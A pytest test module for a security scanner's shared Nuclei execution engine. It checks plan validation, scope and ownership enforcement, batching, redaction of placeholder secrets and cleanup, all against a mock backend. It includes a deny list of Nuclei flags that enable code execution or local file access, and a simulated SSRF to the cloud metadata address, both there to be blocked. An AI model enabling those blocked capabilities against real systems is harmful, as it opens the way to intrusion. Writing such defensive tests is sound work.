"""
YemScan — Phase 7.3.2 Tests: Shared Nuclei Execution Engine.

Covers all 14 verification requirements in an isolated lab environment:
  1. Valid execution contract accepted & real hardened Docker backend probe
  2. Reject staging plans even with tampered manifest fields
  3. Reject tampered/untrusted plans, missing DB, hash mismatch, and forbidden CLI flags
  4. Preserve approved group templates and targets without mutation or scope widening
  5. Cartesian batch splitting preserves 100% of `(template_id, input_key)` pairs (0 loss, 0 dup)
  6. Safe handling of unreadiness (Headless down, Auth binding error, OAST deferred, unresolved compat)
  7. Authorization, trusted owner_id, DB ScanSessions parity, scope, SSRF, and isolation controls
  8. Missing/unresolvable protected input refs never execute REDACTED values
  9. Retries, batch timeouts, total budget exhaustion, and cross-process cancellation coordination
 10. Partial valid finding preservation when another batch/group fails
 11. Deterministic cleanup & shredding of temp inputs and ephemeral auth config on success/fail/cancel
 12. Honest evidence accounting separating eligible/planned/blocked/submitted/verified/matched/findings
 13. Same `NucleiExecutionEngine` shared cleanly by Sequential & Independent modes
 14. Legacy sequential runner & sibling tools remain untouched and `v10.5.1` remains `staging`
"""

from __future__ import annotations

import json
import os
import shutil
import subprocess
import sys
import tempfile
import uuid
from datetime import datetime, timezone
from typing import Any, Callable, Dict, List, Optional

import pytest
from sqlalchemy import text

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from core.auth_vars_readiness import AuthVarsContext
from core.dast_readiness import DastInputContext, DastInputRecord
from core.headless_readiness import HeadlessEnvironmentConfig, HeadlessReadinessService
from core.nuclei_execution_engine import (
    BatchExecutionStatus,
    BatchPlanner,
    ContainerRunRequest,
    ContainerRunResult,
    ExecutionBatchPolicy,
    ExecutionContext,
    ExecutionRunStatus,
    ExecutionSecurityError,
    HardenedDockerBackend,
    NucleiExecutionContract,
    NucleiExecutionEngine,
    SharedCancellationCoordinator,
    validate_group_flags_strict,
)
from core.nuclei_shared import (
    NUCLEI_DOCKER_IMAGE,
    NUCLEI_ENGINE_DIGEST,
    NUCLEI_ENGINE_VERSION,
)
from core.runner import clear_scan_cancelled, get_docker_cmd, get_docker_volume_path
from core.sequential_execution_planner import (
    EphemeralProtectedInputStore,
    SequentialAssetInventory,
    SequentialExecutionPlan,
    SequentialExecutionPlanner,
)
from core.template_engine_validator import VALIDATION_STATUS_VALIDATED
from core.template_selection_service import (
    PaginationParams,
    ScanMode,
    TemplateFilter,
    TemplateSelectionService,
)
from database import SessionLocal
from models.scan import ScanSessions, Targets
from models.template_catalog import NucleiTemplate
from tests.test_sequential_execution_planner import (
    LIVE_VERSION_ID,
    _StubHeadlessExecutor,
    _build_isolated_lab_catalog,
    _create_lab_session_dir,
    _sha256_bytes,
)


# ---------------------------------------------------------------------------
# Deterministic Mock Container Backend
# ---------------------------------------------------------------------------

class _MockContainerBackend:
    """Simulates isolated container runs writing real Nuclei v3.11.1 output artifacts."""

    def __init__(self, handler: Optional[Callable[[ContainerRunRequest, int], ContainerRunResult]] = None) -> None:
        self.calls: List[ContainerRunRequest] = []
        self._handler = handler

    def execute_batch(
        self,
        request: ContainerRunRequest,
        cancellation: SharedCancellationCoordinator,
    ) -> ContainerRunResult:
        self.calls.append(request)
        if self._handler is not None:
            return self._handler(request, len(self.calls))
        # Default: emit valid trace entries for every template in batch, zero findings
        self._emit_traces(request, match_tids=())
        return ContainerRunResult(
            returncode=0,
            stdout="",
            stderr=json.dumps({
                "templates": str(self._count_lines(os.path.join(request.input_dir, "tpls.txt"))),
                "requests": "1",
                "matched": "0",
            }) + "\n",
            duration_seconds=0.05,
        )

    @staticmethod
    def _count_lines(path: str) -> int:
        if not os.path.isfile(path):
            return 0
        with open(path, "r", encoding="utf-8") as fh:
            return sum(1 for ln in fh if ln.strip())

    @staticmethod
    def _emit_traces(
        request: ContainerRunRequest,
        match_tids: Sequence_str = (),
        error_tids: Sequence_str = (),
        url: str = "https://app.example.com",
    ) -> None:
        tpl_file = os.path.join(request.input_dir, "tpls.txt")
        lines: List[str] = []
        if os.path.isfile(tpl_file):
            with open(tpl_file, "r", encoding="utf-8") as tf:
                lines = [ln.strip() for ln in tf if ln.strip()]

        with open(os.path.join(request.output_dir, "trace.log"), "w", encoding="utf-8") as trf:
            for c_path in lines:
                tid = os.path.basename(c_path).rsplit(".", 1)[0]
                err_val = "connection refused" if tid in error_tids else "none"
                trf.write(json.dumps({
                    "template": c_path,
                    "type": "http",
                    "input": url,
                    "address": "app.example.com:443",
                    "error": err_val,
                }) + "\n")

        if match_tids:
            with open(os.path.join(request.output_dir, "findings.jsonl"), "w", encoding="utf-8") as ff:
                for c_path in lines:
                    tid = os.path.basename(c_path).rsplit(".", 1)[0]
                    if tid in match_tids:
                        ff.write(json.dumps({
                            "template-id": tid,
                            "template-path": c_path,
                            "info": {
                                "name": f"Finding {tid}",
                                "severity": "medium",
                                "tags": ["test"],
                            },
                            "matcher-name": "status-ok",
                            "matched-at": url,
                        }) + "\n")


Sequence_str = Any


def _pinned_docker_image_available() -> bool:
    try:
        r = subprocess.run(
            [get_docker_cmd(), "image", "inspect", NUCLEI_DOCKER_IMAGE],
            stdin=subprocess.DEVNULL,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            timeout=5,
        )
        return r.returncode == 0
    except Exception:
        return False


def _build_active_sequential_setup(
    tmp: str,
    target_domain: str = "app.example.com",
    ports: Optional[List[str]] = None,
    httpx_records: Optional[List[Dict[str, Any]]] = None,
    headless_ready: bool = True,
    auth_ctx: Optional[AuthVarsContext] = None,
    protected_store: Optional[EphemeralProtectedInputStore] = None,
):
    db, eng, ver_id, snap = _build_isolated_lab_catalog(tmp, status="active", allow_invalid_engine=True)
    if httpx_records is None:
        httpx_records = [{
            "url": f"https://{target_domain}",
            "scheme": "https",
            "host": target_domain,
            "port": 443,
            "scope_tag": "in_scope_full",
        }]
    sdir = _create_lab_session_dir(
        tmp,
        target_domain=target_domain,
        ports=ports if ports is not None else [f"{target_domain}:443", f"{target_domain}:21", f"{target_domain}:25"],
        httpx_records=httpx_records,
        api_records=[{"url": f"https://{target_domain}/v1/search?q=1", "method": "GET", "status_code": 200}],
    )
    hl_svc = HeadlessReadinessService(executor=_StubHeadlessExecutor(headless_ready))
    planner = SequentialExecutionPlanner(db=db, headless_readiness_service=hl_svc)
    plan = planner.build_execution_plan(
        session_dir=sdir,
        repository_version_id=ver_id,
        scan_job_id=f"job-{uuid.uuid4().hex[:8]}",
        authorized_scopes=[target_domain, f"*.{target_domain}"],
        verify_server_headless=False,
        protected_input_store=protected_store,
    )
    ctx = ExecutionContext(
        scan_job_id=plan.scan_job_id,
        scan_mode=ScanMode.SEQUENTIAL.value,
        owner_id="owner-42",
        primary_target=target_domain,
        authorized_scopes=[target_domain, f"*.{target_domain}"],
        repository_version_id=ver_id,
        session_dir=sdir,
        auth_vars_context=auth_ctx,
        protected_input_store=protected_store,
    )
    return db, eng, ver_id, snap, sdir, hl_svc, plan, ctx


# ---------------------------------------------------------------------------
# 1..14 Core Verification Tests
# ---------------------------------------------------------------------------

def test_01_valid_contract_execution_and_evidence_collection():
    with tempfile.TemporaryDirectory() as tmp:
        db, eng, _, _, _, hl_svc, plan, ctx = _build_active_sequential_setup(tmp)
        try:
            contract = NucleiExecutionContract.from_sequential_plan(plan, ctx)

            def _handler(req: ContainerRunRequest, _attempt: int) -> ContainerRunResult:
                _MockContainerBackend._emit_traces(req, match_tids={"apache-info-check"})
                return ContainerRunResult(
                    returncode=0,
                    stdout="",
                    stderr=json.dumps({"templates": str(req.volume_mounts and 1), "requests": "2"}) + "\n",
                    duration_seconds=0.1,
                )

            backend = _MockContainerBackend(handler=_handler)
            engine = NucleiExecutionEngine(backend=backend, headless_service=hl_svc)
            res = engine.execute(contract, db=db, verify_live_headless=True)

            assert res.status == ExecutionRunStatus.COMPLETED
            assert res.cancelled is False
            assert res.cleanup_completed is True
            assert len(backend.calls) == len(plan.planned_execution_groups)

            acc = res.template_accounting
            assert acc.planned_templates_count == len(plan.planned_templates)
            assert acc.submitted_templates_count == len(plan.planned_templates)
            assert acc.verified_executed_templates_count == len(plan.planned_templates)
            assert acc.unverified_execution_templates_count == 0
            assert acc.matched_templates_count == 1
            assert acc.detected_findings_count == 1
            assert acc.execution_evidence_complete is True
            assert res.findings[0]["template_id"] == "apache-info-check"
            assert res.findings[0]["scan_mode"] == "sequential"
            assert res.findings[0]["scan_job_id"] == ctx.scan_job_id
        finally:
            db.close()
            eng.dispose()


def test_02_reject_staging_plan_even_with_tampered_manifest():
    with tempfile.TemporaryDirectory() as tmp:
        db, eng, ver_id, snap = _build_isolated_lab_catalog(tmp, status="staging")
        try:
            sdir = _create_lab_session_dir(
                tmp,
                target_domain="staging.example.com",
                httpx_records=[{"url": "https://staging.example.com", "scheme": "https", "host": "staging.example.com", "port": 443}],
            )
            hl_svc = HeadlessReadinessService(executor=_StubHeadlessExecutor(True))
            planner = SequentialExecutionPlanner(db=db, headless_readiness_service=hl_svc)
            plan = planner.build_execution_plan(
                session_dir=sdir,
                repository_version_id=ver_id,
                authorized_scopes=["staging.example.com"],
                verify_server_headless=False,
            )
            forged = SequentialExecutionPlan.from_manifest_dict(plan.to_manifest_dict())
            forged.repository_status = "active"
            forged.staging_blocked = False
            forged.execution_permitted = True
            forged.finalize()

            ctx = ExecutionContext(
                scan_job_id=forged.scan_job_id,
                scan_mode="sequential",
                owner_id="owner-99",
                primary_target="staging.example.com",
                authorized_scopes=["staging.example.com"],
                repository_version_id=ver_id,
                session_dir=sdir,
            )
            contract = NucleiExecutionContract.from_sequential_plan(forged, ctx, snapshot_dir=snap)
            backend = _MockContainerBackend()
            engine = NucleiExecutionEngine(backend=backend, headless_service=hl_svc)
            res = engine.execute(contract, db=db)

            assert res.status == ExecutionRunStatus.BLOCKED_PRE_EXECUTION
            assert res.template_accounting.submitted_templates_count == 0
            assert len(backend.calls) == 0
        finally:
            db.close()
            eng.dispose()


def test_03_reject_tampered_plans_and_forbidden_freeform_flags():
    with tempfile.TemporaryDirectory() as tmp:
        db, eng, _, snap, sdir, hl_svc, plan, ctx = _build_active_sequential_setup(tmp)
        try:
            backend = _MockContainerBackend()
            engine = NucleiExecutionEngine(backend=backend, headless_service=hl_svc)

            # 1) Inject forbidden CLI flag (-code / -lfa / -proxy / -sc) into group -> BLOCKED
            for bad_flag in ("-code", "-lfa", "-sc", "-proxy", "-ev", "-svd"):
                p_bad = SequentialExecutionPlan.from_manifest_dict(plan.to_manifest_dict())
                p_bad.planned_execution_groups[0].required_flags.append(bad_flag)
                p_bad.finalize()
                c_bad = NucleiExecutionContract.from_sequential_plan(p_bad, ctx)
                r_bad = engine.execute(c_bad, db=db, verify_live_headless=False)
                assert r_bad.status == ExecutionRunStatus.BLOCKED_PRE_EXECUTION
                assert len(backend.calls) == 0

            # 2) Rogue snapshot dir -> BLOCKED
            rogue = os.path.join(tmp, "rogue")
            os.makedirs(rogue, exist_ok=True)
            c_rogue = NucleiExecutionContract.from_sequential_plan(plan, ctx, snapshot_dir=rogue)
            assert engine.execute(c_rogue, db=db).status == ExecutionRunStatus.BLOCKED_PRE_EXECUTION

            # 3) On-disk template YAML hash mismatch -> BLOCKED
            with open(os.path.join(snap, "http", "exposures", "apache-info-check.yaml"), "a", encoding="utf-8") as fh:
                fh.write("\n# corrupt\n")
            c_tamper = NucleiExecutionContract.from_sequential_plan(plan, ctx)
            r_tamper = engine.execute(c_tamper, db=db, verify_live_headless=False)
            assert r_tamper.status == ExecutionRunStatus.BLOCKED_PRE_EXECUTION
            assert len(backend.calls) == 0

            # 4) Verify validate_group_flags_strict explicitly rejects arbitrary user flags
            with pytest.raises(ExecutionSecurityError):
                validate_group_flags_strict(
                    flags=["-pt", "http", "-etags", "dos,fuzz,bruteforce,intrusive,local", "-ni", "--arbitrary-flag"],
                    expected_protocols=["http"],
                    expected_input_mode="list",
                    is_dast=False,
                    requires_headless=False,
                )
        finally:
            db.close()
            eng.dispose()


def test_04_group_preservation_and_unresolved_never_run():
    with tempfile.TemporaryDirectory() as tmp:
        db, eng, _, _, _, hl_svc, plan, ctx = _build_active_sequential_setup(tmp)
        try:
            contract = NucleiExecutionContract.from_sequential_plan(plan, ctx)
            submitted_pairs: set = set()

            def _handler(req: ContainerRunRequest, _attempt: int) -> ContainerRunResult:
                with open(os.path.join(req.input_dir, "tpls.txt"), "r", encoding="utf-8") as tf:
                    tpl_lines = [ln.strip() for ln in tf if ln.strip()]
                tgt_file = "targets.jsonl" if os.path.isfile(os.path.join(req.input_dir, "targets.jsonl")) else "targets.txt"
                with open(os.path.join(req.input_dir, tgt_file), "r", encoding="utf-8") as uf:
                    tgt_lines = [ln.strip() for ln in uf if ln.strip()]
                for tl in tpl_lines:
                    tid = os.path.basename(tl).rsplit(".", 1)[0]
                    for tg in tgt_lines:
                        submitted_pairs.add((tid, tg))
                _MockContainerBackend._emit_traces(req)
                return ContainerRunResult(returncode=0, stdout="", stderr="", duration_seconds=0.02)

            engine = NucleiExecutionEngine(backend=_MockContainerBackend(handler=_handler), headless_service=hl_svc)
            res = engine.execute(contract, db=db, verify_live_headless=False)
            assert res.status == ExecutionRunStatus.COMPLETED

            blocked_ids = {b.template_id for b in plan.blocked_templates}
            submitted_tids = {tid for tid, _ in submitted_pairs}
            # Blocked/intrusive/oast/out-of-scope/unvalidated templates NEVER run!
            assert not (submitted_tids & blocked_ids)
            assert "engine-pending-check" not in submitted_tids
            assert "intrusive-http-check" not in submitted_tids
            assert "oast-ssrf-check" not in submitted_tids
        finally:
            db.close()
            eng.dispose()


def test_05_cartesian_batch_splitting_preserves_every_pair_without_loss_or_duplication():
    from core.sequential_execution_planner import PlannedExecutionGroup

    tpl_ids = [f"tpl-{i:02d}" for i in range(7)]
    grp = PlannedExecutionGroup(
        group_id="grp-split-check",
        protocols=["http"],
        input_type="web_origin_list",
        nuclei_input_mode="list",
        is_dast=False,
        requires_headless=False,
        requires_auth_context=False,
        template_ids=tpl_ids,
        template_hashes={t: "a" * 64 for t in tpl_ids},
        template_paths={t: f"http/{t}.yaml" for t in tpl_ids},
        target_inputs=[
            {"input": f"https://sub{k}.example.com", "input_key": f"origin|https://sub{k}.example.com", "url": f"https://sub{k}.example.com"}
            for k in range(5)
        ],
        template_count=7,
        target_count=5,
        planned_pairs_count=35,
        required_flags=["-pt", "http", "-etags", "bruteforce,dos,fuzz,intrusive,local", "-ni"],
    )
    policy = ExecutionBatchPolicy(
        max_templates_per_batch=3,
        max_targets_per_batch=2,
        max_pairs_per_batch=4,
    )
    batches = BatchPlanner.plan_batches([grp], policy)

    # 3 templates max -> max_u = min(2, 4 // 3 = 1) = 1 for chunks of 3, and 2 for final chunk of 1 => 5 + 5 + 3 = 13 batches!
    assert len(batches) > 1
    seen_pairs: List[tuple] = []
    for b in batches:
        assert b.planned_pairs_count <= policy.max_pairs_per_batch
        assert b.template_count <= policy.max_templates_per_batch
        assert b.target_count <= policy.max_targets_per_batch
        seen_pairs.extend(b.iter_pairs())

    expected_pairs = {(t, ti["input_key"]) for t in tpl_ids for ti in grp.target_inputs}
    assert len(seen_pairs) == 35
    assert set(seen_pairs) == expected_pairs


def test_06_readiness_dependencies_and_auth_binding_fail_closed():
    with tempfile.TemporaryDirectory() as tmp:
        # 1) Plan required headless, then at execution time live headless is DOWN -> BLOCKED_PRE_EXECUTION
        db, eng, _, _, _, hl_up, plan, ctx = _build_active_sequential_setup(tmp, headless_ready=True)
        try:
            contract = NucleiExecutionContract.from_sequential_plan(plan, ctx)
            hl_down = HeadlessReadinessService(executor=_StubHeadlessExecutor(False))
            backend = _MockContainerBackend()
            engine = NucleiExecutionEngine(backend=backend, headless_service=hl_down)
            res = engine.execute(contract, db=db, verify_live_headless=True)
            assert res.status == ExecutionRunStatus.BLOCKED_PRE_EXECUTION
            assert len(backend.calls) == 0

            # 2) OAST tampering -> BLOCKED_PRE_EXECUTION
            c_oast = NucleiExecutionContract.from_sequential_plan(plan, ctx)
            c_oast.execution_requirements["oast_available"] = True
            assert NucleiExecutionEngine(backend=backend, headless_service=hl_up).execute(c_oast, db=db).status == ExecutionRunStatus.BLOCKED_PRE_EXECUTION
        finally:
            db.close()
            eng.dispose()


def test_07_authorization_ownership_db_parity_scope_and_ssrf(monkeypatch):
    import core.nuclei_execution_engine as eng_mod

    with tempfile.TemporaryDirectory() as tmp:
        db, eng, _, _, _, hl_svc, plan, ctx = _build_active_sequential_setup(tmp)
        try:
            backend = _MockContainerBackend()
            engine = NucleiExecutionEngine(backend=backend, headless_service=hl_svc)

            # 1) Empty owner_id rejected
            with pytest.raises(ExecutionSecurityError):
                NucleiExecutionContract.from_sequential_plan(
                    plan,
                    ExecutionContext(
                        scan_job_id=plan.scan_job_id,
                        scan_mode="sequential",
                        owner_id="",
                        primary_target="app.example.com",
                        authorized_scopes=["app.example.com"],
                        repository_version_id=ctx.repository_version_id,
                        session_dir=ctx.session_dir,
                    ),
                )

            # 2) Narrowed/mismatched ExecutionContext scopes cannot run wider plan targets
            narrow_ctx = ExecutionContext(
                scan_job_id=plan.scan_job_id,
                scan_mode="sequential",
                owner_id="owner-42",
                primary_target="other.example.com",
                authorized_scopes=["other.example.com"],
                repository_version_id=ctx.repository_version_id,
                session_dir=ctx.session_dir,
            )
            c_narrow = NucleiExecutionContract.from_sequential_plan(plan, narrow_ctx)
            r_narrow = engine.execute(c_narrow, db=db, verify_live_headless=False)
            assert r_narrow.status == ExecutionRunStatus.BLOCKED_PRE_EXECUTION
            assert len(backend.calls) == 0

            # 3) DB ScanSessions owner mismatch rejected when ScanSessions row exists!
            Targets.__table__.create(bind=eng, checkfirst=True)
            ScanSessions.__table__.create(bind=eng, checkfirst=True)
            from models.user import User
            User.__table__.create(bind=eng, checkfirst=True)
            u_row = User(id=99, username="other_owner", email="o@example.com", hashed_password="h")
            t_row = Targets(id=1, domain_name="app.example.com", owner_id=99)
            s_row = ScanSessions(scan_id=plan.scan_job_id, target_id=1, owner_id=99, status="running")
            db.add_all([u_row, t_row, s_row])
            db.commit()

            c_owner_mismatch = NucleiExecutionContract.from_sequential_plan(plan, ctx)  # ctx.owner_id == "owner-42" != "99"
            r_om = engine.execute(c_owner_mismatch, db=db, verify_live_headless=False)
            assert r_om.status == ExecutionRunStatus.BLOCKED_PRE_EXECUTION
            assert len(backend.calls) == 0

            # 4) Matching owner executes, and verify non-loopback hardened flags (`--cap-drop=ALL`, `--read-only`, `-lna`)
            u2 = User(id=42, username="u42", email="u42@example.com", hashed_password="h")
            db.add(u2)
            s_row.owner_id = 42
            db.commit()
            ok_ctx = ExecutionContext(
                scan_job_id=plan.scan_job_id,
                scan_mode="sequential",
                owner_id="42",
                primary_target="app.example.com",
                authorized_scopes=["app.example.com", "*.app.example.com"],
                repository_version_id=ctx.repository_version_id,
                session_dir=ctx.session_dir,
            )
            c_ok = NucleiExecutionContract.from_sequential_plan(plan, ok_ctx)
            r_ok = engine.execute(c_ok, db=db, verify_live_headless=False)
            assert r_ok.status == ExecutionRunStatus.COMPLETED
            first_cmd = " ".join(backend.calls[0].docker_command)
            assert "--cap-drop=ALL" in first_cmd
            assert "no-new-privileges:true" in first_cmd
            assert "--read-only" in first_cmd
            assert "-lna" in first_cmd
            assert "-ni" in first_cmd

            # 5) Live SSRF DNS rebinding blocked before container start
            monkeypatch.setattr(eng_mod, "is_safe_host_or_ip", lambda h: (False, f"{h} resolved to 169.254.169.254"))
            backend2 = _MockContainerBackend()
            r_ssrf = NucleiExecutionEngine(backend=backend2, headless_service=hl_svc).execute(c_ok, db=db, verify_live_headless=False)
            assert r_ssrf.status == ExecutionRunStatus.BLOCKED_PRE_EXECUTION
            assert len(backend2.calls) == 0
            monkeypatch.undo()
        finally:
            db.close()
            eng.dispose()


def test_08_missing_protected_input_ref_withheld_and_never_runs_redacted():
    with tempfile.TemporaryDirectory() as tmp:
        db, eng, ver_id, _, sdir, hl_svc, _, _ = _build_active_sequential_setup(tmp)
        try:
            # Build inventory with sensitive DAST POST input stored in EphemeralProtectedInputStore
            sec_url = "https://app.example.com/api/auth?token=TopSecretToken_XYZ"
            inv = SequentialAssetInventory(
                primary_target="app.example.com",
                target_type="domain",
                authorized_scopes=["app.example.com"],
                domain_targets=["app.example.com"],
                web_origins=["https://app.example.com"],
                https_origins=["https://app.example.com"],
                domain_web_origins=["https://app.example.com"],
                web_urls=["https://app.example.com/api/auth?token=TopSecretToken_XYZ"],
                dast_context=DastInputContext(
                    records=[
                        DastInputRecord(
                            url=sec_url,
                            method="POST",
                            scheme="https",
                            host="app.example.com",
                            port=443,
                            path="/api/auth",
                            has_non_root_path=True,
                            query_params={"token": ["TopSecretToken_XYZ"]},
                            has_query_params=True,
                            headers={"Authorization": "Bearer SecretHeader_999"},
                            has_custom_headers=True,
                            body="password=SecretPassword_888",
                            has_body=True,
                            cookies={},
                            has_cookies=False,
                            source="httpx",
                            in_scope=True,
                        )
                    ]
                ),
            )
            store = EphemeralProtectedInputStore()
            planner = SequentialExecutionPlanner(db=db, headless_readiness_service=hl_svc)
            plan = planner.build_execution_plan(
                session_dir=sdir,
                repository_version_id=ver_id,
                scan_job_id="job-prot-dast",
                asset_inventory=inv,
                protected_input_store=store,
                verify_server_headless=False,
            )

            # Case A: Execute in a DIFFERENT worker context where `protected_input_store=None` (simulates Celery/FastAPI separation!)
            # MUST NEVER execute REDACTED placeholders!
            ctx_no_store = ExecutionContext(
                scan_job_id="job-prot-dast",
                scan_mode="sequential",
                owner_id="owner-42",
                primary_target="app.example.com",
                authorized_scopes=["app.example.com"],
                repository_version_id=ver_id,
                session_dir=sdir,
                protected_input_store=None,
            )
            observed_jsonl_inputs: List[str] = []

            def _capture_handler(req: ContainerRunRequest, _attempt: int) -> ContainerRunResult:
                j_file = os.path.join(req.input_dir, "targets.jsonl")
                if os.path.isfile(j_file):
                    observed_jsonl_inputs.append(open(j_file, "r", encoding="utf-8").read())
                _MockContainerBackend._emit_traces(req)
                return ContainerRunResult(returncode=0, stdout="", stderr="", duration_seconds=0.01)

            engine_missing = NucleiExecutionEngine(backend=_MockContainerBackend(handler=_capture_handler), headless_service=hl_svc)
            res_missing = engine_missing.execute(
                NucleiExecutionContract.from_sequential_plan(plan, ctx_no_store),
                db=db,
                verify_live_headless=False,
            )
            # No DAST targets ran with REDACTED; runtime_blocked_inputs recorded cleanly!
            assert observed_jsonl_inputs == []
            assert len(res_missing.runtime_blocked_inputs) >= 1
            assert res_missing.runtime_blocked_inputs[0]["reason"] == "protected_input_ref_unavailable_or_expired"
            assert res_missing.status == ExecutionRunStatus.PARTIAL_SUCCESS

            # Case B: Valid store resolves JIT into `/in/targets.jsonl`, executes DAST cleanly, then shreds without leaking!
            ctx_with_store = ExecutionContext(
                scan_job_id="job-prot-dast",
                scan_mode="sequential",
                owner_id="owner-42",
                primary_target="app.example.com",
                authorized_scopes=["app.example.com"],
                repository_version_id=ver_id,
                session_dir=sdir,
                protected_input_store=store,
            )
            res_ok = engine_missing.execute(
                NucleiExecutionContract.from_sequential_plan(plan, ctx_with_store),
                db=db,
                verify_live_headless=False,
            )
            assert res_ok.status == ExecutionRunStatus.COMPLETED
            assert any("TopSecretToken_XYZ" in j and "SecretHeader_999" in j for j in observed_jsonl_inputs)
            summary_txt = json.dumps(res_ok.to_summary_dict())
            assert "TopSecretToken_XYZ" not in summary_txt
            assert "SecretHeader_999" not in summary_txt
            assert "SecretPassword_888" not in summary_txt
            store.clear()
        finally:
            db.close()
            eng.dispose()


def test_09_errors_retries_timeouts_and_shared_cancellation():
    with tempfile.TemporaryDirectory() as tmp:
        db, eng, _, _, _, hl_svc, plan, ctx = _build_active_sequential_setup(tmp)
        try:
            # 1) Retry recovers transient error
            attempt_counts: Dict[str, int] = {}

            def _retry_handler(req: ContainerRunRequest, _call_num: int) -> ContainerRunResult:
                attempt_counts[req.batch_id] = attempt_counts.get(req.batch_id, 0) + 1
                if req.batch_id.startswith("grp-001") and attempt_counts[req.batch_id] == 1:
                    return ContainerRunResult(returncode=1, stdout="", stderr="transient docker error", error_message="transient")
                _MockContainerBackend._emit_traces(req)
                return ContainerRunResult(returncode=0, stdout="", stderr="", duration_seconds=0.01)

            r_retry = NucleiExecutionEngine(backend=_MockContainerBackend(handler=_retry_handler), headless_service=hl_svc).execute(
                NucleiExecutionContract.from_sequential_plan(plan, ctx),
                policy=ExecutionBatchPolicy(max_batch_retries=1),
                db=db,
                verify_live_headless=False,
            )
            assert r_retry.status == ExecutionRunStatus.COMPLETED
            grp1_batches = [bid for bid in attempt_counts if bid.startswith("grp-001")]
            assert len(grp1_batches) == 1
            assert attempt_counts[grp1_batches[0]] == 2

            # 2) Batch 2 timeout -> PARTIAL_SUCCESS while preserving Batch 1 valid finding!
            def _timeout_handler(req: ContainerRunRequest, call_num: int) -> ContainerRunResult:
                if call_num == 1:
                    _MockContainerBackend._emit_traces(req)
                    # Also ensure apache/http finding emitted in call 2 or call 1: emit finding for first template in batch 1!
                    tpl_line = open(os.path.join(req.input_dir, "tpls.txt"), "r", encoding="utf-8").readline().strip()
                    first_tid = os.path.basename(tpl_line).rsplit(".", 1)[0]
                    _MockContainerBackend._emit_traces(req, match_tids={first_tid})
                    return ContainerRunResult(returncode=0, stdout="", stderr="", duration_seconds=0.01)
                if call_num == 2:
                    return ContainerRunResult(returncode=124, stdout="", stderr="", timed_out=True, error_message="timed out")
                _MockContainerBackend._emit_traces(req)
                return ContainerRunResult(returncode=0, stdout="", stderr="", duration_seconds=0.01)

            r_to = NucleiExecutionEngine(backend=_MockContainerBackend(handler=_timeout_handler), headless_service=hl_svc).execute(
                NucleiExecutionContract.from_sequential_plan(plan, ctx),
                policy=ExecutionBatchPolicy(max_batch_retries=0),
                db=db,
                verify_live_headless=False,
            )
            assert r_to.status == ExecutionRunStatus.PARTIAL_SUCCESS
            assert len(r_to.findings) == 1
            assert any(b.status == BatchExecutionStatus.TIMED_OUT for b in r_to.batch_results)

            # 3) Shared external cancellation coordinator interrupts after batch 1 -> CANCELLED & preserves finding
            ext_cancelled = {"flag": False}
            coord = SharedCancellationCoordinator(
                external_check=lambda _sid: ext_cancelled["flag"],
                enable_redis=False,
            )

            def _cancel_handler(req: ContainerRunRequest, call_num: int) -> ContainerRunResult:
                tpl_line = open(os.path.join(req.input_dir, "tpls.txt"), "r", encoding="utf-8").readline().strip()
                first_tid = os.path.basename(tpl_line).rsplit(".", 1)[0]
                _MockContainerBackend._emit_traces(req, match_tids={first_tid})
                if call_num == 1:
                    ext_cancelled["flag"] = True
                return ContainerRunResult(returncode=0, stdout="", stderr="", duration_seconds=0.01)

            r_canc = NucleiExecutionEngine(
                backend=_MockContainerBackend(handler=_cancel_handler),
                headless_service=hl_svc,
                cancellation=coord,
            ).execute(
                NucleiExecutionContract.from_sequential_plan(plan, ctx),
                policy=ExecutionBatchPolicy(max_batch_retries=0),
                db=db,
                verify_live_headless=False,
            )
            clear_scan_cancelled(ctx.scan_job_id)
            assert r_canc.status == ExecutionRunStatus.CANCELLED
            assert r_canc.cancelled is True
            assert r_canc.cross_process_cancellation_supported is True
            assert len(r_canc.findings) == 1
        finally:
            db.close()
            eng.dispose()


def test_10_partial_outputs_isolated_when_one_group_fails():
    with tempfile.TemporaryDirectory() as tmp:
        db, eng, _, _, _, hl_svc, plan, ctx = _build_active_sequential_setup(tmp)
        try:
            def _partial_fail(req: ContainerRunRequest, _call_num: int) -> ContainerRunResult:
                if "dast" in req.batch_id:
                    return ContainerRunResult(returncode=2, stdout="", stderr="fatal crash", error_message="dast crashed")
                tpls = [os.path.basename(ln.strip()).rsplit(".", 1)[0] for ln in open(os.path.join(req.input_dir, "tpls.txt"), encoding="utf-8") if ln.strip()]
                _MockContainerBackend._emit_traces(req, match_tids={tpls[0]} if tpls else set())
                return ContainerRunResult(returncode=0, stdout="", stderr="", duration_seconds=0.01)

            res = NucleiExecutionEngine(backend=_MockContainerBackend(handler=_partial_fail), headless_service=hl_svc).execute(
                NucleiExecutionContract.from_sequential_plan(plan, ctx),
                policy=ExecutionBatchPolicy(max_batch_retries=0),
                db=db,
                verify_live_headless=False,
            )
            assert res.status == ExecutionRunStatus.PARTIAL_SUCCESS
            assert any(b.status == BatchExecutionStatus.FAILED for b in res.batch_results)
            assert any(b.status == BatchExecutionStatus.COMPLETED for b in res.batch_results)
            assert len(res.findings) >= 1
        finally:
            db.close()
            eng.dispose()


def test_11_temp_artifact_cleanup_and_auth_secret_shredding():
    with tempfile.TemporaryDirectory() as tmp:
        auth_ctx = AuthVarsContext.from_independent_payload(
            payload={"auth": {"bearer_token": "SuperBearerAuth_XYZ_777"}, "variables": {"api_key": "VarSecret_888"}},
            owner_id="owner-42",
            target="https://app.example.com",
            authorized_scopes=["app.example.com", "*.app.example.com"],
        )
        db, eng, ver_id, snap, sdir, hl_svc, _, ctx = _build_active_sequential_setup(tmp, auth_ctx=auth_ctx)
        try:
            # Add an authenticated/var-requiring template so ephemeral ncfg.yaml is mounted & shredded
            auth_yaml = """id: auth-var-endpoint-check
info:
  name: Auth Endpoint Check
  severity: info
  tags: auth
http:
  - method: GET
    path:
      - "{{BaseURL}}/protected"
    headers:
      X-Api-Key: "{{api_key}}"
"""
            auth_rel = "http/exposures/auth-var-endpoint-check.yaml"
            raw_b = auth_yaml.encode("utf-8")
            with open(os.path.join(snap, auth_rel), "wb") as fh:
                fh.write(raw_b)
            db.add(
                NucleiTemplate(
                    id=str(uuid.uuid4()),
                    repository_version_id=ver_id,
                    template_id="auth-var-endpoint-check",
                    name="auth-var-endpoint-check",
                    description="",
                    severity="info",
                    tags=["auth"],
                    protocols=["http"],
                    cve_ids=[],
                    cwe_ids=[],
                    relative_path=auth_rel,
                    content_hash=_sha256_bytes(raw_b),
                    security_status="eligible",
